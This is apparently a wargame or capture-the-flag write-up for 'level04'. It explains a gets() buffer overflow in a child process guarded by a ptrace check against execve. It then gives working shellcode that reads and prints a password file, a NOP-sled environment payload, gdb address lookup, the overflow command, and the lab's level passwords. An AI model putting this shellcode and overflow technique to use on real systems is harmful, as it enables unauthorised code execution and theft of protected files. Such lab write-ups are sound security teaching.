## Access for level04
```
kgv3tkEb9h2mLkRsPkXRfc2mHbjMxQzvb2FrgKkf
```

## Explanation

This program creates a child process that uses the `gets` function to write data into a buffer, making it vulnerable to a buffer overflow attack. In the parent process, a call to `ptrace(PTRACE_PEEKUSER, child, 0x2c, 0)` checks the child’s system call number. If it equals `0xb` (the syscall number for execve), the parent immediately terminates the child process — preventing us from executing shellcode.

Therefore, instead of using `execve`, we need to craft alternative byte code that reads and prints the password directly.


## Exploitation

> compile the assembly code at `resources/read_password.asm`

```
as --32 -o read_password.o read_password.asm
```

> Read the byte code

```
objdump -d read_password.o | grep -oP '^\s+\S+:\s+(\S{2} )+' | grep -oP '(\S{2} )+' | awk '{for(i=1; i<=NF;i++) printf "\\x%s", $i}'
```

> Export the byte code

```
export SHELLCODE=`python -c 'print "\x90" * 800 + "\x31\xc0\x50\x68\x70\x61\x73\x73\x68\x30\x35\x2f\x2e\x68\x65\x76\x65\x6c\x68\x72\x73\x2f\x6c\x68\x2f\x75\x73\x65\x68\x68\x6f\x6d\x65\x68\x2f\x2f\x2f\x2f\x89\xe3\x31\xc9\x31\xd2\xb0\x05\xcd\x80\x89\xc3\x89\xe1\x31\xd2\xb2\x28\xb0\x03\xcd\x80\x31\xdb\xb3\x01\x89\xe1\x31\xd2\xb2\x28\xb0\x04\xcd\x80\x31\xdb\xb0\x01\xcd\x80"'`
```

> Get the address of env

```
(gdb) x/40wx *environ
```

Let's pick 0xffffd54e who is located in the middle of the nops instructions. Transforme it into little endian `\x4e\xd5\xff\xff`

> Payload

```
printf "%.156d"'\x4e\xd5\xff\xff' | ./level04
Give me some shellcode, k
3v8QLcN5SAhPaZZfEasfmXdwyR59ktDEMAwHF3aNchild is exiting...
```

## Flag for level05
```
Level Pass: 3v8QLcN5SAhPaZZfEasfmXdwyR59ktDEMAwHF3aN
```
